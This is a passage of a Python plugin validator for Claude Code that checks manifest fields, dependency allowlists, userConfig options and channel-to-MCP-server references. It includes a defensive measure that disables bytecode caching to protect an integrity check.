#!/usr/bin/env python3
"""
Claude Code Plugin Validator

Comprehensive validation suite for Claude Code plugins.
Validates structure, manifest, hooks, skills, scripts, MCP servers, and
since v2.65.0 the whole-repo lint pass via `cpv_lint_engine.lint_repo`
(15 languages, gitignore-aware, uvx/bunx/docker fallback for tool
resolution — strict-by-default missing-tool detection).

Usage:
    uv run python scripts/validate_plugin.py /path/to/plugin
    uv run python scripts/validate_plugin.py --verbose
    uv run python scripts/validate_plugin.py --json
    uv run python scripts/validate_plugin.py --marketplace-only
    uv run python scripts/validate_plugin.py --skip-platform-checks windows

Flags:
    --marketplace-only: Skip plugin.json requirement for marketplace-only
                        distribution (strict=false). When using strict=false,
                        plugin.json should NOT exist (causes CLI issues).

    --skip-platform-checks: Skip platform-specific checks.
                        Valid platforms: windows, macos, linux
                        Use without args to skip all platform checks.
                        Example: --skip-platform-checks windows
                        Example: --skip-platform-checks (skips all)

Exit codes:
    0 - All checks passed (or only INFO/PASSED/WARNING/NIT)
    1 - CRITICAL issues found
    2 - MAJOR issues found
    3 - MINOR issues found
    4 - NIT issues found (--strict mode only)
"""

from __future__ import annotations

import argparse
import difflib
import fnmatch
import glob as _glob
import json
import os
import platform
import posixpath
import re
import shlex
import subprocess
import sys
import time
import unicodedata
from pathlib import Path
from typing import Any, cast

import yaml

# #256: never read or write bytecode in a process that runs the integrity check. A
# __pycache__/*.pyc whose header matches the verified .py is loaded INSTEAD of it, so a
# planted pyc runs unverified code while verify_self_integrity() passes (and a pyc for the
# verifier itself makes the check pass for a tampered source). This block must stay inline
# and run before the first CPV import: a shared helper would itself be loaded from a pyc.
# Pointing the prefix at this file (an existing regular file, absolute so a changed working
# directory cannot matter) makes every cache read fail with OSError, so every module is
# compiled from source; no trusted cache directory is introduced. The environment copies
# reach child interpreters. Gated so that tests importing this module leave their own
# process untouched.
if __name__ in ("__main__", "__mp_main__"):
    sys.dont_write_bytecode = True
    sys.pycache_prefix = os.path.abspath(__file__)
    os.environ["PYTHONDONTWRITEBYTECODE"] = "1"
    os.environ["PYTHONPYCACHEPREFIX"] = os.path.abspath(__file__)

from cpv_dependency_schema import validate_dependency_element
from cpv_lint_engine import lint_repo as run_lint_engine
from cpv_mod_register_scan import scan_types_contract
from cpv_validation_common import (
    COLORS,
    ValidationReport,
    _git_run,
    _is_vendored_root_dir,
    check_remote_execution_guard,
    distrust_git_in,
    emit_phase_done,
    emit_phase_start,
    git_is_distrusted,
    git_proves_tree,
    gitignored_unshipped_paths,
    is_untracked_in_git,
    load_cpv_config,
    # Segment-aware `..` check shared with validate_marketplace (CC 2.1.265/.268
    # accept a directory named `..tools`); one rule, no drifting local copy.
    path_has_traversal,
    path_is_unshipped,
    publish_py_creates_dependency_tag,
    removed_cpv_size_keys_present,
    save_report_and_print_summary,
    tracked_but_gitignored_paths,
    url_check_phase_timeout,
    validate_component_name,
    validate_md_file_paths,
    validate_md_urls,
    validate_no_absolute_paths,
    validate_toc_embedding,
    warn_inert_cpv_keys,
)
from detect_language import detect_languages
from detect_lockfiles import detect_lockfiles
from gitignore_filter import GitignoreFilter
from validate_agent import validate_agent as validate_agent_full
from validate_command import validate_command as validate_command_full
from validate_documentation import validate_documentation as validate_documentation_full
from validate_encoding import validate_encoding as validate_encoding_full
from validate_hook import (
    HookValidationReport,
    find_user_config_interpolations,
    unquoted_plugin_root_in_shell,
    user_config_shell_finding,
    validate_hooks_data,
)
from validate_hook import (
    validate_hooks as validate_hook_file,
)
from validate_hook_precedence import (
    validate_hook_precedence as validate_hook_precedence_file,
)
from validate_lsp import validate_plugin_lsp
from validate_mcp import validate_plugin_mcp
from validate_rules import validate_rules_directory

# Import comprehensive skill validator (190+ rules from AgentSkills OpenSpec, Nixtla, Meta-Skills)
from validate_skill_comprehensive import validate_skill as validate_skill_comprehensive

IS_WINDOWS = platform.system() == "Windows"

# Module-level gitignore filter — initialized in main(), used by scan functions
_gi: GitignoreFilter | None = None


# Plugin-name pattern (kebab-case) — mirrors cpv_validation_common.NAME_PATTERN but
# expressed here as a local regex so dependency + channel validators don't reach out.
# A leading digit is valid (TRDD-ZO54IL46), as in NAME_PATTERN: the marketplace
# manifest reference says names start "with a letter or digit".
_PLUGIN_NAME_RE = re.compile(r"^[a-z0-9]+(-[a-z0-9]+)*$")

# Identifier pattern for userConfig keys — Python-style identifier.
_IDENTIFIER_RE = re.compile(r"^[a-zA-Z_][a-zA-Z0-9_]*$")

# Monitor `when` pattern — "always" or "on-skill-invoke:<kebab-skill-name>".
_MONITOR_WHEN_RE = re.compile(r"^always$|^on-skill-invoke:[a-z0-9-]+$")

# Dependency semver-RANGE validation lives in the shared SSOT module
# cpv_dependency_schema (is_valid_semver_range), imported via
# validate_dependency_element above — so validate_plugin and validate_marketplace
# share one copy (issue #106). The plugin's OWN exact-version regex below is a
# separate concern and stays here.

# Exact semver for a plugin's OWN `version` (semver.org §2): full
# MAJOR.MINOR.PATCH, no leading zeros, optional -prerelease / +build, FULLY
# anchored. Unlike the dependency-RANGE check (cpv_dependency_schema), a plugin
# version is a single concrete version, not a range — `re.match(r"^\d+\.\d+\.\d+", v)`
# (no `$`) wrongly accepted trailing garbage ("1.2.3foo"), extra components
# ("1.2.3.4"), and leading zeros ("01.02.03"), all of which break the
# version-bump / publish tooling that consumes this field.
_PLUGIN_VERSION_RE = re.compile(
    r"^(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)"
    r"(?:-[0-9A-Za-z.-]+)?(?:\+[0-9A-Za-z.-]+)?$"
)


def _safe_load_marketplace_json(path: Path) -> dict[str, Any] | None:
    """Read+parse a ``marketplace.json`` file. Returns None on any error.

    Used by ``discover_hosting_marketplace`` so a malformed marketplace.json
    on the filesystem never crashes the plugin validator — it just falls
    back to the no-context INFO behaviour. Validation of the marketplace
    file itself is the marketplace-validator's job, not the plugin
    validator's.
    """
    try:
        if not path.is_file():
            return None
        text = path.read_text(encoding="utf-8")
    except (OSError, UnicodeDecodeError):
        return None
    try:
        data = json.loads(text)
    except json.JSONDecodeError:
        return None
    return data if isinstance(data, dict) else None


def discover_hosting_marketplace(plugin_root: Path) -> dict[str, Any] | None:
    """Auto-discover the hosting marketplace.json for a plugin on disk.

    Returns the parsed marketplace.json dict (or ``None`` when no hosting
    marketplace is on the filesystem). The result is suitable to pass as the
    ``hosting_marketplace=`` kwarg on ``validate_manifest`` /
    ``validate_dependencies``.

    Discovery order (first match wins — Layout C beats Layout B beats cache):

      1. **Layout C — marketplace-in-plugin.** Plugin's own
         ``.claude-plugin/marketplace.json`` exists at ``plugin_root``.
      2. **Layout B — nested monorepo.** Walk up at most 3 parents looking
         for ``<parent>/.claude-plugin/marketplace.json``. (3 is enough to
         cover ``<mkt>/plugins/<name>/`` and one extra for safety while
         keeping the walk bounded.)
      3. **Cache layout.** ``~/.claude/plugins/cache/<mkt>/<plugin>/`` —
         the immediate parent's ``.claude-plugin/marketplace.json``. This
         is the dominant deployment shape after ``claude plugin install``.

    On a malformed marketplace.json the function returns None rather than
    raising — that surface is owned by ``validate_marketplace.py`` and the
    plugin validator must not crash on a sibling's bad JSON.
    """
    plugin_root = Path(plugin_root)

    # 1. Layout C — self-marketplace
    self_mkt = plugin_root / ".claude-plugin" / "marketplace.json"
    layout_c = _safe_load_marketplace_json(self_mkt)
    if layout_c is not None:
        return layout_c

    # 2. Layout B — walk up looking for a parent .claude-plugin/marketplace.json.
    #    Bound the walk to 3 levels so we don't scan the entire filesystem
    #    for an arbitrarily-deep nesting.
    seen: set[Path] = set()
    parent = plugin_root.parent
    for _ in range(3):
        if parent in seen or parent == parent.parent:
            break
        seen.add(parent)
        parent_mkt = parent / ".claude-plugin" / "marketplace.json"
        layout_b = _safe_load_marketplace_json(parent_mkt)
        if layout_b is not None:
            return layout_b
        parent = parent.parent

    # 3. Cache layout — ~/.claude/plugins/cache/<mkt>/<plugin>/.
    #    Already covered by step 2 when the parent has .claude-plugin/marketplace.json.
    #    Some cache layouts put marketplace.json directly at the cache-mkt root
    #    (no .claude-plugin/ wrapper). Try that fallback too.
    direct_parent_mkt = plugin_root.parent / "marketplace.json"
    return _safe_load_marketplace_json(direct_parent_mkt)


def validate_dependencies(
    manifest: dict[str, Any],
    report: ValidationReport,
    hosting_marketplace: dict[str, Any] | None = None,
) -> None:
    """Validate the ``dependencies`` array per plugin-dependencies.md:29-67.

    Each entry is either:
      * a bare string (plugin name only), or
      * a dict ``{name, version?, marketplace?}``.

    ``name`` is required and must match the plugin kebab-case name pattern.
    ``version`` is optional and must parse as a syntactic semver range.
    ``marketplace`` is optional and must also match the name pattern.
    Extra unknown sub-keys produce a MINOR finding so consumers notice.

    ``hosting_marketplace`` (TRDD-20108ab7, v2.22.3) is the parsed
    ``marketplace.json`` of the marketplace hosting the plugin under
    validation. When supplied, cross-marketplace dependency references are
    checked against the marketplace's ``allowCrossMarketplaceDependenciesOn``
    allowlist (per plugin-dependencies.md:54-79 — the canonical spec field
    name). The dict MUST contain a ``name`` key identifying the hosting
    marketplace; the allowlist is read from
    ``hosting_marketplace["allowCrossMarketplaceDependenciesOn"]`` (optional,
    defaults to empty allowlist). Pass ``None`` to skip cross-marketplace
    allowlist checks (e.g. when validating a plugin in isolation without
    marketplace context) — in that case an INFO is emitted per cross-dep.

    Backward-compat: an earlier CPV release used the non-spec name
    ``allowedDependencyMarketplaces``. Plugins that still ship that key
    are honoured as a fallback (with a NIT nudge to rename to the spec
    field).
    """
    if "dependencies" not in manifest:
        return
    deps = manifest["dependencies"]
    if not isinstance(deps, list):
        report.major(
            f"'dependencies' must be an array, got {type(deps).__name__} (plugin-dependencies.md:29)",
            ".claude-plugin/plugin.json",
        )
        return
    # Resolve hosting-marketplace context (TRDD-20108ab7).
    hosting_name: str | None = None
    hosting_allowlist: list[str] | None = None
    if isinstance(hosting_marketplace, dict):
        raw_name = hosting_marketplace.get("name")
        if isinstance(raw_name, str) and raw_name:
            hosting_name = raw_name
        # Spec name (plugin-dependencies.md): allowCrossMarketplaceDependenciesOn.
        # Fall back to the legacy name allowedDependencyMarketplaces only when
        # the spec name is absent — emit a NIT so authors rename to the spec.
        raw_allow = hosting_marketplace.get("allowCrossMarketplaceDependenciesOn")
        if raw_allow is None:
            raw_allow_legacy = hosting_marketplace.get("allowedDependencyMarketplaces")
            if raw_allow_legacy is not None:
                report.nit(
                    "marketplace.json uses legacy 'allowedDependencyMarketplaces' — "
                    "rename to the spec field 'allowCrossMarketplaceDependenciesOn' "
                    "(plugin-dependencies.md:54-79). Both names are honoured but the "
                    "legacy alias is removed in a future release.",
                    ".claude-plugin/marketplace.json",
                )
                raw_allow = raw_allow_legacy
        if isinstance(raw_allow, list):
            # Keep only string items — bad items are the marketplace validator's job.
            hosting_allowlist = [x for x in raw_allow if isinstance(x, str) and x]
    for i, entry in enumerate(deps):
        # Schema checks (string-or-object, kebab name, semver range, marketplace
        # FORMAT, unknown sub-keys) come from the shared SSOT helper so
        # validate_marketplace validates the SAME dependency-element shape
        # (issue #106). The helper is report-agnostic — emit each finding on
        # this report at its returned severity.
        for level, message in validate_dependency_element(i, entry):
            if level == "MAJOR":
                report.major(message, ".claude-plugin/plugin.json")
            elif level == "WARNING":
                report.warning(message, ".claude-plugin/plugin.json")
            elif level == "MINOR":
                report.minor(message, ".claude-plugin/plugin.json")
        # Cross-marketplace allowlist enforcement (TRDD-20108ab7) is NOT part of
        # the shared element schema — it needs the hosting-marketplace context
        # and is a plugin-only concern, so it stays inline here. Runs only when
        # the dep is a well-formed object with a syntactically-valid
        # `marketplace` name (the helper above already flagged a bad format).
        if (
            isinstance(entry, dict)
            and isinstance(entry.get("marketplace"), str)
            and _PLUGIN_NAME_RE.match(entry["marketplace"])
        ):
            market = entry["marketplace"]
            # When a dep declares a DIFFERENT marketplace from the hosting one,
            # the target MUST appear in the hosting marketplace's
            # `allowCrossMarketplaceDependenciesOn` list — otherwise the
            # dependency is blocked at install time.
            if hosting_marketplace is None:
                # Validating in isolation — informational only.
                report.info(
                    f"'dependencies[{i}].marketplace' = '{market}' is a cross-marketplace "
                    "reference; allowlist check skipped (no hosting marketplace context)",
                    ".claude-plugin/plugin.json",
                )
            elif hosting_name is None:
                # A hosting marketplace WAS supplied/discovered but it has no
                # usable `name` — the cross-marketplace allowlist is keyed on
                # the hosting name, so the check below cannot run. Without
                # this branch the enforcement was silently skipped (a
                # malformed marketplace.json bypassing the install-blocking
                # check). Surface it as INFO so the gap is visible; the
                # missing `name` itself is the marketplace validator's hard
                # error to report, not the plugin's.
                report.info(
                    f"'dependencies[{i}].marketplace' = '{market}' is a cross-marketplace "
                    "reference, but the hosting marketplace.json has no usable 'name' — "
                    "allowlist check skipped. Fix the hosting marketplace.json's 'name' "
                    "so cross-marketplace dependencies can be enforced.",
                    ".claude-plugin/plugin.json",
                )
            elif market != hosting_name:
                if hosting_allowlist is None or market not in hosting_allowlist:
                    allow_desc = sorted(hosting_allowlist) if hosting_allowlist is not None else "<none declared>"
                    report.major(
                        f"'dependencies[{i}].marketplace' = '{market}' is not in the hosting "
                        f"marketplace's allowCrossMarketplaceDependenciesOn allowlist "
                        f"({allow_desc}) — cross-marketplace dependency is blocked at install time "
                        "with a 'cross-marketplace' error (plugin-dependencies.md:54-79). Add "
                        f"'{market}' to the root marketplace.json's "
                        "allowCrossMarketplaceDependenciesOn array OR remove the marketplace field.",
                        ".claude-plugin/plugin.json",
                    )
                else:
                    report.passed(
                        f"'dependencies[{i}].marketplace' = '{market}' allowlisted "
                        "for cross-marketplace resolution",
                        ".claude-plugin/plugin.json",
                    )
    if deps:
        report.passed(f"'dependencies' schema valid: {len(deps)} entry(ies)", ".claude-plugin/plugin.json")


# v2.1.121 — userConfig per-key `type` enum (5 values).
USER_CONFIG_TYPE_ENUM = frozenset({"string", "number", "boolean", "directory", "file"})

# Maps each userConfig `type` to the Python type(s) a `default` value may hold.
# directory/file are path strings. bool is handled specially for "number" (a
# bool is a subclass of int but is NOT a valid numeric default).
USER_CONFIG_TYPE_TO_PYTHON: dict[str, tuple[type, ...]] = {
    "string": (str,),
    "number": (int, float),
    "boolean": (bool,),
    "directory": (str,),
    "file": (str,),
}


def _option_has_forbidden_char(option: str) -> bool:
    """True when ``option`` holds a character the options rules forbid.

    plugins-reference.md: "Don't use control characters, invisible characters,
    characters that change text direction, or spaces other than a regular space".
    Cc = control, Cf = format (zero-width + bidi controls), Zl/Zp = line/paragraph
    separators, Zs other than U+0020 = non-regular spaces.
    """
    for ch in option:
        cat = unicodedata.category(ch)
        if cat in ("Cc", "Cf", "Zl", "Zp") or (cat == "Zs" and ch != " "):
            return True
    return False


def _validate_user_config_options(key: str, entry: dict[str, Any], report: ValidationReport) -> None:
    """Check ``userConfig.<key>.options`` against the documented rules (CC v2.1.271).

    plugins-reference.md "Limit a field to fixed options" lists eight rules and
    ends: "If you break any of these rules, the plugin fails to load." A plugin
    that cannot load is broken, so every rule is MAJOR. It also says "If you
    declare `options` on any field, users on Claude Code versions before
    v2.1.271 can't load the plugin" — a compatibility note, not a defect, so
    that one is a non-blocking WARNING.
    """
    where = ".claude-plugin/plugin.json"
    field = f"userConfig.{key}.options"
    report.warning(f"'{field}' requires Claude Code v2.1.271+ — older versions can't load this plugin", where)
    options = entry["options"]
    # "List at least one option, each 1 to 64 characters long"
    if not isinstance(options, list) or not options:
        report.major(f"'{field}' must be a non-empty array of strings (plugin fails to load)", where)
        return
    # "Set `type` to `string`"
    if entry.get("type") != "string":
        report.major(f"'{field}' requires type 'string', got {entry.get('type')!r} (plugin fails to load)", where)
    # "Don't set `multiple` or `sensitive` to `true`"
    for flag in ("multiple", "sensitive"):
        if entry.get(flag) is True:
            report.major(f"'{field}' cannot be combined with {flag}: true (plugin fails to load)", where)
    seen: set[str] = set()
    for i, opt in enumerate(options):
        if not isinstance(opt, str) or not 1 <= len(opt) <= 64:
            report.major(f"'{field}[{i}]' must be a string of 1 to 64 characters (plugin fails to load)", where)
            continue
        # "Don't start or end an option with a space"
        if opt != opt.strip(" "):
            report.major(f"'{field}[{i}]' = {opt!r} starts or ends with a space (plugin fails to load)", where)
        if _option_has_forbidden_char(opt):
            report.major(
                f"'{field}[{i}]' = {opt!r} contains a control, invisible, bidi or non-regular-space character "
                "(plugin fails to load)",
                where,
            )
        # "Don't list the same option twice, even in a different letter case"
        folded = opt.casefold()
        if folded in seen:
            report.major(f"'{field}[{i}]' = {opt!r} duplicates an earlier option (case-insensitive; plugin fails to load)", where)
        seen.add(folded)
    # "Set `default` to one of the options" / "If you leave `default` unset, set `required` to `true`"
    if "default" in entry:
        if entry["default"] not in options:
            report.major(f"'userConfig.{key}.default' must be one of its options (plugin fails to load)", where)
    elif entry.get("required") is not True:
        report.major(f"'{field}' without a default requires required: true (plugin fails to load)", where)


def validate_user_config_structure(manifest: dict[str, Any], report: ValidationReport) -> None:
    """Validate the ``userConfig`` root per plugins-reference.md (v2.1.121).

    Per-key fields:
      Required: type, title, description
      Optional: sensitive, required, default, multiple, min, max
    Type enum: string | number | boolean | directory | file

    Keys must be valid identifiers (CLAUDE_PLUGIN_OPTION_<KEY> env-var derivation).
    """
    if "userConfig" not in manifest:
        return
    uc = manifest["userConfig"]
    if not isinstance(uc, dict):
        # This helper is the single source of truth for userConfig (the inline
        # block in validate_manifest was removed in v2.106 to stop double-counting
        # — the duplicate findings inflated the MAJOR count). It must therefore
        # emit the non-dict MAJOR itself.
        report.major(
            f"'userConfig' must be an object, got {type(uc).__name__}",
            ".claude-plugin/plugin.json",
        )
        return
    # v2.1.121 spec — full sub-field set (9 fields total).
    known_sub = frozenset(
        {
            "type",
            "title",
            "description",
            "sensitive",
            "required",
            "default",
            "multiple",
            "min",
            "max",
            # v2.1.271 — fixed-choice picker (plugins-reference.md "Limit a field
            # to fixed options"); rules checked by _validate_user_config_options.
            "options",
        }
    )
    required_sub = frozenset({"type", "title", "description"})
    for key, entry in uc.items():
        if not isinstance(key, str) or not _IDENTIFIER_RE.match(key):
            report.major(
                f"'userConfig.{key}' key must be a valid identifier — needed for the "
                "CLAUDE_PLUGIN_OPTION_<KEY> env-var export",
                ".claude-plugin/plugin.json",
            )
            continue
        if not isinstance(entry, dict):
            # SSOT: emit the non-dict-entry MAJOR here (the inline block that
            # used to own it was removed in v2.106 to stop double-counting).
            report.major(
                f"'userConfig.{key}' must be an object with 'title' and 'type', got {type(entry).__name__}",
                ".claude-plugin/plugin.json",
            )
            continue

        # v2.1.121 — required sub-fields.
        for req in required_sub:
            if req not in entry:
                report.major(
                    f"'userConfig.{key}' missing required sub-field '{req}' (spec requires type, title, description)",
                    ".claude-plugin/plugin.json",
                )

        # type — enum validation.
        if "type" in entry:
            t = entry["type"]
            if not isinstance(t, str):
                report.major(
                    f"'userConfig.{key}.type' must be a string, got {type(t).__name__}",
                    ".claude-plugin/plugin.json",
                )
            elif t not in USER_CONFIG_TYPE_ENUM:
                report.major(
                    f"'userConfig.{key}.type' = {t!r} is not a valid type "
                    f"(expected one of: {sorted(USER_CONFIG_TYPE_ENUM)})",
                    ".claude-plugin/plugin.json",
                )

        # title — must be a non-empty string.
        if "title" in entry:
            title = entry["title"]
            if not isinstance(title, str) or not title.strip():
                report.major(
                    f"'userConfig.{key}.title' must be a non-empty string",
                    ".claude-plugin/plugin.json",
                )

        # description — REQUIRED per spec (plugins-reference.md:473, "Required: Yes");
        # its presence is enforced by the `required_sub` loop above (which emits the
        # missing-sub-field MAJOR). This block only adds the type check when present.
        if "description" in entry and not isinstance(entry["description"], str):
            report.major(
                f"'userConfig.{key}.description' must be a string, got {type(entry['description']).__name__}",
                ".claude-plugin/plugin.json",
            )

        # sensitive / required / multiple — boolean.
        for bool_field in ("sensitive", "required", "multiple"):
            if bool_field in entry and not isinstance(entry[bool_field], bool):
                report.major(
                    f"'userConfig.{key}.{bool_field}' must be a boolean, got {type(entry[bool_field]).__name__}",
                    ".claude-plugin/plugin.json",
                )

        # min / max — only meaningful for type: number.
        for num_field in ("min", "max"):
            if num_field in entry:
                v = entry[num_field]
                if not isinstance(v, (int, float)) or isinstance(v, bool):
                    report.major(
                        f"'userConfig.{key}.{num_field}' must be a number, got {type(v).__name__}",
                        ".claude-plugin/plugin.json",
                    )
                elif entry.get("type") not in (None, "number"):
                    report.minor(
                        f"'userConfig.{key}.{num_field}' set on non-number type "
                        f"({entry.get('type')!r}) — only meaningful for type: number",
                        ".claude-plugin/plugin.json",
                    )

        # multiple is only meaningful for type: string per spec.
        if entry.get("multiple") is True and entry.get("type") not in (None, "string"):
            report.minor(
                f"'userConfig.{key}.multiple' set on non-string type "
                f"({entry.get('type')!r}) — only meaningful for type: string",
                ".claude-plugin/plugin.json",
            )

        # default/type-match — when BOTH a valid type and a default are present
        # their runtime types must agree (the inline block that used to own this
        # check was removed in v2.106). bool is a subclass of int, so exclude it
        # when the declared type is "number".
        declared = entry.get("type")
        if "default" in entry and isinstance(declared, str) and declared in USER_CONFIG_TYPE_ENUM:
            expected_py_types = USER_CONFIG_TYPE_TO_PYTHON.get(declared, ())
            default_value = entry["default"]
            is_match = isinstance(default_value, expected_py_types)
            if declared == "number" and isinstance(default_value, bool):
                is_match = False
            # A `multiple: true` string option takes an ARRAY of strings, so its
            # default is a list of str (TRDD-ZO54IL46). Plugin manifest reference,
            # userConfig table: "`multiple` | No | For `string`, allows an array of
            # strings". Without this, a correct list default drew a MAJOR. The
            # finding is kept when `multiple` is absent or false, and when any list
            # item is not a string.
            if (
                declared == "string"
                and entry.get("multiple") is True
                and isinstance(default_value, list)
                and all(isinstance(item, str) for item in default_value)
            ):
                is_match = True
            if not is_match:
                report.major(
                    f"'userConfig.{key}.default' type ({type(default_value).__name__}) "
                    f"does not match declared type ({declared})",
                    ".claude-plugin/plugin.json",
                )

        if "options" in entry:
            _validate_user_config_options(key, entry, report)

        # Unknown sub-fields — MINOR so authors notice typos.
        for extra in set(entry.keys()) - known_sub:
            report.minor(
                f"'userConfig.{key}.{extra}' is not a recognized sub-field (recognized: {sorted(known_sub)})",
                ".claude-plugin/plugin.json",
            )


_PLUGIN_ROOT_DIR_PATTERN = re.compile(r"\$\{?CLAUDE_PLUGIN_ROOT\}?[/\\]+([A-Za-z0-9_.\-]+)[/\\]")


def _extract_referenced_dirs_from_text(text: str) -> set[str]:
    """Find folder names referenced as `${CLAUDE_PLUGIN_ROOT}/<dir>/...` in text.

    Returns the lowercase set of distinct first-level folder names found. Used to
    discover plugin-bundled folders that the manifest legitimately uses, so the
    "non-standard directory" warning doesn't false-positive on e.g. `mcp-server/`
    when `.mcp.json` has `"command": "node", "args": ["${CLAUDE_PLUGIN_ROOT}/mcp-server/index.js"]`.
    """
    return {m.group(1).lower() for m in _PLUGIN_ROOT_DIR_PATTERN.finditer(text)}


def _walk_for_command_args(node: Any) -> list[str]:
    """Recursively collect string values from `command` / `url` / `args` / `env` keys.

    `command` and `url` contribute their string value; `args` contributes its
    string list items; `env` contributes its dict's string values. Used to
    discover plugin-bundled folders referenced from the manifest.
    """
    out: list[str] = []
    if isinstance(node, dict):
        for k, v in node.items():
            if k in ("command", "url") and isinstance(v, str):
                out.append(v)
            elif k == "args" and isinstance(v, list):
                out.extend(s for s in v if isinstance(s, str))
            elif k == "env" and isinstance(v, dict):
                out.extend(s for s in v.values() if isinstance(s, str))
            else:
                out.extend(_walk_for_command_args(v))
    elif isinstance(node, list):
        for item in node:
            out.extend(_walk_for_command_args(item))
    return out


def _collect_manifest_referenced_dirs(plugin_root: Path) -> set[str]:
    """Discover plugin-bundled folders referenced from the manifest.

    Scans .mcp.json, .lsp.json, hooks/hooks.json, monitors/monitors.json, and
    plugin.json's inline mcpServers/lspServers/hooks/monitors fields for
    `${CLAUDE_PLUGIN_ROOT}/<dirname>/...` patterns. Returns the lowercase set of
    distinct first-level folder names found. Failures (missing file, malformed
    JSON, etc.) are silently ignored — this is a hint generator, not a validator.
    """
    referenced: set[str] = set()

    def _safe_load(p: Path) -> Any:
        if not p.exists():
            return None
        try:
            return json.loads(p.read_text(encoding="utf-8"))
        except (json.JSONDecodeError, OSError):
            return None

    # Standard root-level config files
    for cfg_path in (
        plugin_root / ".mcp.json",
        plugin_root / ".lsp.json",
        plugin_root / "hooks" / "hooks.json",
        plugin_root / "monitors" / "monitors.json",
    ):
        data = _safe_load(cfg_path)
        if data is not None:
            for s in _walk_for_command_args(data):
                referenced |= _extract_referenced_dirs_from_text(s)

    # Inline plugin.json fields (mcpServers / lspServers / hooks / monitors)
    manifest = _safe_load(plugin_root / ".claude-plugin" / "plugin.json")
    if isinstance(manifest, dict):
        for field in ("mcpServers", "lspServers", "hooks", "monitors", "channels"):
            value = manifest.get(field)
            if value is None:
                continue
            # Three mutually-exclusive shapes (audit NIT lsp #8 — the old
            # `if (dict,list)` + `if str` + `elif list` double-processed a list
            # and read as dead code):
            #   dict → inline object, walk directly
            #   str  → path reference, load the file and walk it
            #   list → array of EITHER inline objects OR path-string references
            if isinstance(value, dict):
                for s in _walk_for_command_args(value):
                    referenced |= _extract_referenced_dirs_from_text(s)
            elif isinstance(value, str):
                ref_path = value[2:] if value.startswith("./") else value
                ref_file = plugin_root / ref_path
                ref_data = _safe_load(ref_file)
                if ref_data is not None:
                    for s in _walk_for_command_args(ref_data):
                        referenced |= _extract_referenced_dirs_from_text(s)
            elif isinstance(value, list):
                for entry in value:
                    if isinstance(entry, str):
                        ref_path = entry[2:] if entry.startswith("./") else entry
                        ref_file = plugin_root / ref_path
                        ref_data = _safe_load(ref_file)
                        if ref_data is not None:
                            for s in _walk_for_command_args(ref_data):
                                referenced |= _extract_referenced_dirs_from_text(s)
                    else:
                        for s in _walk_for_command_args(entry):
                            referenced |= _extract_referenced_dirs_from_text(s)

    return referenced


def _mcp_server_keys(manifest: dict[str, Any], plugin_root: Path) -> set[str] | None:
    """Resolve the set of declared MCP server names.

    Returns ``None`` when the set cannot be determined (e.g. ``mcpServers``
    is a path string that cannot be loaded) so callers can skip cross-ref
    checks rather than emit false-positive MAJORs.
    """
    if "mcpServers" not in manifest:
        return set()
    mcp = manifest["mcpServers"]
    if isinstance(mcp, dict):
        # Inline object — either {name: config, ...} directly, or the MCP-standard
        # wrapper shape {"mcpServers": {name: config, ...}}.
        if "mcpServers" in mcp and isinstance(mcp["mcpServers"], dict):
            return set(mcp["mcpServers"].keys())
        return set(mcp.keys())
    if isinstance(mcp, str):
        # Strip ONLY the literal "./" prefix — NOT a character-set strip.
        # `"./.mcp.json".lstrip("./")` is "mcp.json" (lstrip removes every
        # leading '.' and '/'), which mangles the standard `.mcp.json` dotfile
        # so `is_file()` fails, this returns None, and the channels validator
        # silently skips its server cross-reference (audit HIGH). The `[2:]`
        # slice idiom (already used at the inline-walk above) preserves the
        # leading dot of dotfile names.
        rel = mcp[2:] if mcp.startswith("./") else mcp
        mcp_path = (plugin_root / rel).resolve()
        if not mcp_path.is_file():
            return None
        try:
            data = json.loads(mcp_path.read_text(encoding="utf-8"))
        except (json.JSONDecodeError, OSError):
            return None
        if isinstance(data, dict):
            if "mcpServers" in data and isinstance(data["mcpServers"], dict):
                return set(data["mcpServers"].keys())
            return set(data.keys())
        return None
    return None


def validate_channels_structure(manifest: dict[str, Any], plugin_root: Path, report: ValidationReport) -> None:
    """Validate the ``channels`` array per plugins-reference.md:438-455.

    Each entry is a dict with required ``server`` (string). ``server`` MUST
    match a key in the plugin's ``mcpServers``. ``mcpServers`` may be an
    inline dict or a path string pointing at an MCP config — when it's a path
    we try to resolve it from ``plugin_root``; if the file cannot be loaded
    we skip the cross-reference check rather than emit a false positive.

    The optional per-entry ``userConfig`` follows the same schema as the
    top-level one; we validate structure inline since the helper is scoped
    to the root manifest.
    """
    if "channels" not in manifest:
        return
    channels = manifest["channels"]
    if not isinstance(channels, list):
        report.major(
            f"'channels' must be an array, got {type(channels).__name__} (plugins-reference.md:438)",
            ".claude-plugin/plugin.json",
        )
        return
    mcp_keys = _mcp_server_keys(manifest, plugin_root)
    for i, entry in enumerate(channels):
        if not isinstance(entry, dict):
            report.major(
                f"'channels[{i}]' must be an object (plugins-reference.md:438-455)",
                ".claude-plugin/plugin.json",
            )
            continue
        # server — required + cross-reference
        if "server" not in entry:
            report.major(
                f"'channels[{i}]' missing required 'server' field (plugins-reference.md:438-455)",
                ".claude-plugin/plugin.json",
            )
        elif not isinstance(entry["server"], str):
            report.major(
                f"'channels[{i}].server' must be a string, got {type(entry['server']).__name__}",
                ".claude-plugin/plugin.json",
            )
        elif mcp_keys is not None and entry["server"] not in mcp_keys:
            # mcp_keys may be empty (no mcpServers declared) — still a MAJOR
            # because channels[].server MUST reference an existing MCP server.
            report.major(
                f"'channels[{i}].server' = '{entry['server']}' does not match any key in mcpServers "
                "(plugins-reference.md:438-455)",
                ".claude-plugin/plugin.json",
            )
        # per-channel userConfig — optional; reuse identifier + type checks.
        if "userConfig" in entry:
            cuc = entry["userConfig"]
            if not isinstance(cuc, dict):
                report.major(
                    f"'channels[{i}].userConfig' must be an object, got {type(cuc).__name__}",
                    ".claude-plugin/plugin.json",
                )
            else:
                for ck, cv in cuc.items():
                    if not isinstance(ck, str) or not _IDENTIFIER_RE.match(ck):
                        report.major(
                            f"'channels[{i}].userConfig.{ck}' key must be a valid identifier",
                            ".claude-plugin/plugin.json",
                        )
                    if isinstance(cv, dict):
                        if "description" in cv and not isinstance(cv["description"], str):
                            report.major(
                                f"'channels[{i}].userConfig.{ck}.description' must be a string",
                                ".claude-plugin/plugin.json",
                            )
                        if "sensitive" in cv and not isinstance(cv["sensitive"], bool):
                            report.major(
                                f"'channels[{i}].userConfig.{ck}.sensitive' must be a boolean",
                                ".claude-plugin/plugin.json",
                            )


def _read_skill_md_name(skill_md: Path) -> str | None:
